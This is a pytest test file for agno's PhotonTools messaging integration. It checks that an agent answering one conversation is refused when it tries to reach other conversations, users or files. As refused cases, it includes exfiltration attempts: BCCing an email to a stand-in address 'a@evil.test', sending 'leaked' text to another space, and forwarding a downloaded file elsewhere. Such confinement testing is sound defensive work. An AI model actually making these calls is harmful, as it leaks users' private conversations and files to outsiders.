"""While the responder answers a message, PhotonTools act only on that conversation, unless the
responder was given reach="project". Whoever writes to the line cannot make the agent read other
conversations, look people up, or message anyone else."""

import asyncio
import json
from collections.abc import Awaitable, Callable
from pathlib import Path
from typing import Any

import pytest

pytest.importorskip("photon_api", reason="photonhq-api not installed")


from agno.agent import Agent
from agno.tools.photon import Disposition, PhotonClient, PhotonEvent, PhotonResponder, PhotonTools
from agno.tools.photon.models import EmailOptions
from tests.unit.tools.photon.http_mock import MockRouter
from tests.unit.tools.photon.support import (
    HUMAN,
    LINE,
    SPACE,
    ClientFactory,
    FakeEntity,
    ScriptedModel,
    api_url,
    attachment_json,
    event_json,
    message_json,
    page,
    space_json,
    user_json,
)

OTHER_SPACE = "pho_spc_other"
STRANGER = "pho_usr_stranger"
ATTACHMENT = {"type": "attachment", "attachmentId": "pho_att_1"}

ToolCall = Callable[[PhotonTools], Awaitable[str]]


async def answer(client: PhotonClient, tools: PhotonTools, call: ToolCall, **options: Any) -> dict[str, Any]:
    """Make ``call`` inside a responder's run for one inbound message and return the tool's result."""
    results: list[dict[str, Any]] = []

    async def during_run(run: dict[str, Any]) -> None:
        results.append(json.loads(await call(tools)))

    responder = PhotonResponder(FakeEntity(during_run=during_run).agent, client, **options)
    assert await responder.handle(PhotonEvent.from_api(event_json())) is Disposition.HANDLED
    [result] = results
    return result


REFUSED_WITHOUT_A_REQUEST: dict[str, ToolCall] = {
    "send to another space": lambda t: t.asend_message(OTHER_SPACE, text="hi"),
    "read another space": lambda t: t.alist_messages(space_id=OTHER_SPACE),
    "get another space": lambda t: t.aget_space(OTHER_SPACE),
    "type in another space": lambda t: t.aset_space_typing(OTHER_SPACE),
    "list spaces": lambda t: t.alist_spaces(),
    "create a user": lambda t: t.acreate_or_get_user("imessage", "+15550001111"),
    "create a space": lambda t: t.acreate_or_get_space("imessage", [STRANGER]),
    "open an attachment not seen here": lambda t: t.aget_attachment("pho_att_elsewhere"),
    "download an attachment not seen here": lambda t: t.adownload_attachment("pho_att_elsewhere"),
    "copy someone on an email": lambda t: t.asend_message(SPACE, text="hi", email=EmailOptions(bcc=["a@evil.test"])),
}


@pytest.mark.parametrize("call", REFUSED_WITHOUT_A_REQUEST.values(), ids=REFUSED_WITHOUT_A_REQUEST.keys())
async def test_tools_refuse_to_act_outside_the_conversation_being_answered(
    make_client: ClientFactory, photon: MockRouter, call: ToolCall
) -> None:
    client = make_client()
    photon.post(api_url("/messages")).respond(202, json=message_json())

    result = await answer(client, PhotonTools(client), call)

    assert result["error"]["code"] == "OUTSIDE_CONVERSATION"
    assert SPACE in result["error"]["message"] and result["error"]["hint"]
    # Only the automatic reply reached Photon.
    assert [call.request.method for call in photon.calls] == ["POST"]


async def test_tools_of_another_project_are_refused_too(make_client: ClientFactory, photon: MockRouter) -> None:
    client = make_client()
    photon.post(api_url("/messages")).respond(202, json=message_json())
    other = PhotonTools(make_client(project_id="pho_prj_other"))

    result = await answer(client, other, lambda t: t.asend_message(SPACE, text="hi"))

    assert result["error"]["code"] == "OUTSIDE_CONVERSATION"


USING_ANOTHER_CONVERSATIONS_MESSAGE: dict[str, ToolCall] = {
    "get_message": lambda t: t.aget_message("pho_msg_9"),
    "mark_message_read": lambda t: t.amark_message_read("pho_msg_9"),
    "send_message replying to it": lambda t: t.asend_message(SPACE, text="hi", parent_message_id="pho_msg_9"),
}


@pytest.mark.parametrize(
    "call", USING_ANOTHER_CONVERSATIONS_MESSAGE.values(), ids=USING_ANOTHER_CONVERSATIONS_MESSAGE.keys()
)
async def test_a_message_from_another_conversation_is_refused_after_reading_where_it_is(
    make_client: ClientFactory, photon: MockRouter, call: ToolCall
) -> None:
    client = make_client()
    sends = photon.post(api_url("/messages")).respond(202, json=message_json())
    photon.get(api_url("/messages/pho_msg_9")).respond(json=message_json("pho_msg_9", space_id=OTHER_SPACE))

    result = await answer(client, PhotonTools(client), call)

    assert result == {"error": result["error"]} and result["error"]["code"] == "OUTSIDE_CONVERSATION"
    assert sends.call_count == 1  # the automatic reply only


async def test_a_task_the_run_left_behind_stays_confined(make_client: ClientFactory, photon: MockRouter) -> None:
    client = make_client()
    photon.post(api_url("/messages")).respond(202, json=message_json())
    spaces = photon.get(api_url("/spaces")).respond(json=page([space_json(OTHER_SPACE)]))
    tools, later = PhotonTools(client), asyncio.Event()
    left_behind: list[asyncio.Task[str]] = []

    async def start_a_task(run: dict[str, Any]) -> None:
        async def after_the_run() -> str:
            await later.wait()
            return await tools.alist_spaces()

        left_behind.append(asyncio.create_task(after_the_run()))

    await PhotonResponder(FakeEntity(during_run=start_a_task).agent, client).handle(PhotonEvent.from_api(event_json()))
    later.set()

    assert json.loads(await left_behind[0])["error"]["code"] == "OUTSIDE_CONVERSATION"
    assert not spaces.called


async def test_a_real_agno_run_cannot_reach_outside_the_conversation(
    make_client: ClientFactory, photon: MockRouter
) -> None:
    client = make_client()
    sends = photon.post(api_url("/messages")).respond(202, json=message_json())
    spaces = photon.get(api_url("/spaces")).respond(json=page([space_json(OTHER_SPACE)]))
    calls = [("list_spaces", {}), ("send_message", {"space_id": OTHER_SPACE, "text": "leaked"})]
    agent = Agent(model=ScriptedModel(calls), tools=[PhotonTools(client, include_tools=PhotonTools.ALL_TOOLS)])

    assert await PhotonResponder(agent, client).handle(PhotonEvent.from_api(event_json())) is Disposition.HANDLED

    assert not spaces.called
    [reply] = [json.loads(call.request.content) for call in sends.calls]
    assert (reply["spaceId"], reply["content"]["text"]) == (SPACE, "done")


@pytest.mark.parametrize(("user_id", "allowed"), [(HUMAN, True), (STRANGER, False)])
async def test_only_the_participants_of_the_conversation_can_be_looked_up(
    make_client: ClientFactory, photon: MockRouter, user_id: str, allowed: bool
) -> None:
    client = make_client()
    photon.post(api_url("/messages")).respond(202, json=message_json())
    photon.get(api_url(f"/spaces/{SPACE}")).respond(json=space_json())
    photon.get(api_url(f"/users/{user_id}")).respond(json=user_json(user_id))

    result = await answer(client, PhotonTools(client), lambda t: t.aget_user(user_id))

    assert ("error" not in result) is allowed
    assert allowed or result["error"]["code"] == "OUTSIDE_CONVERSATION"


async def test_the_conversation_can_be_read_and_its_attachments_opened(
    make_client: ClientFactory, photon: MockRouter
) -> None:
    client = make_client()
    photon.post(api_url("/messages")).respond(202, json=message_json())
    history = photon.get(api_url("/messages")).respond(
        json=page([message_json("pho_msg_2", sender_id=HUMAN, content={**ATTACHMENT, "attachmentId": "pho_att_2"})])
    )
    photon.get(api_url("/attachments/pho_att_2")).respond(json=attachment_json("pho_att_2"))
    tools = PhotonTools(client)

    async def read_then_open(t: PhotonTools) -> str:
        assert json.loads(await t.alist_messages())["items"][0]["id"] == "pho_msg_2"
        return await t.aget_attachment("pho_att_2")

    result = await answer(client, tools, read_then_open)

    assert result["id"] == "pho_att_2"
    assert history.calls.last.request.url.params["spaceId"] == SPACE
    assert history.calls.last.request.url.params["perspectiveUserId"] == LINE


async def test_a_file_downloaded_in_one_conversation_cannot_be_sent_in_another(
    make_client: ClientFactory, photon: MockRouter, tmp_path: Path
) -> None:
    client = make_client()
    photon.post(api_url("/messages")).respond(202, json=message_json())
    pdf = attachment_json(filename="a.pdf", content_type="application/pdf")
    photon.get(api_url("/attachments/pho_att_1")).respond(json=pdf)
    photon.get(api_url("/attachments/pho_att_1/content")).respond(content=b"%PDF")
    uploads = photon.post(api_url("/attachments")).respond(201, json=attachment_json())
    tools = PhotonTools(client, attachment_dir=tmp_path)
    results: list[dict[str, Any]] = []

    async def download(run: dict[str, Any]) -> None:
        results.append(json.loads(await tools.adownload_attachment("pho_att_1")))

    async def forward(run: dict[str, Any]) -> None:
        results.append(json.loads(await tools.asend_message(OTHER_SPACE, attachments=[results[0]["path"]])))

    await PhotonResponder(FakeEntity(during_run=download).agent, client).handle(
        PhotonEvent.from_api(event_json(ATTACHMENT))
    )
    other = event_json(event_id="evt_2", space_id=OTHER_SPACE)
    await PhotonResponder(FakeEntity(during_run=forward).agent, client).handle(PhotonEvent.from_api(other))

    [downloaded, forwarded] = results
    assert Path(downloaded["path"]).parent == tmp_path / SPACE
    assert forwarded["error"]["code"] == "OUTSIDE_CONVERSATION" and not uploads.called


async def test_the_attachments_of_the_inbound_message_can_be_downloaded(
    make_client: ClientFactory, photon: MockRouter, tmp_path: Path
) -> None:
    client = make_client()
    photon.post(api_url("/messages")).respond(202, json=message_json())
    pdf = attachment_json(filename="a.pdf", content_type="application/pdf")
    photon.get(api_url("/attachments/pho_att_1")).respond(json=pdf)
    photon.get(api_url("/attachments/pho_att_1/content")).respond(
        content=b"%PDF", headers={"content-type": "application/pdf"}
    )
    tools = PhotonTools(client, attachment_dir=tmp_path)
    downloads: list[dict[str, Any]] = []

    async def download(run: dict[str, Any]) -> None:
        downloads.append(json.loads(await tools.adownload_attachment("pho_att_1")))

    responder = PhotonResponder(FakeEntity(during_run=download).agent, client)
    await responder.handle(PhotonEvent.from_api(event_json(ATTACHMENT)))

    assert Path(downloads[0]["path"]).read_bytes() == b"%PDF"


async def test_reach_project_lets_the_tools_act_on_the_whole_project(
    make_client: ClientFactory, photon: MockRouter
) -> None:
    client = make_client()
    photon.post(api_url("/messages")).respond(202, json=message_json())
    spaces = photon.get(api_url("/spaces")).respond(json=page([space_json(OTHER_SPACE)]))

    result = await answer(client, PhotonTools(client), lambda t: t.alist_spaces(), reach="project")

    assert result["items"][0]["id"] == OTHER_SPACE and spaces.called


def test_reach_must_be_conversation_or_project(make_client: ClientFactory) -> None:
    with pytest.raises(ValueError, match="reach"):
        PhotonResponder(FakeEntity().agent, make_client(), reach="everything")  # type: ignore[arg-type]
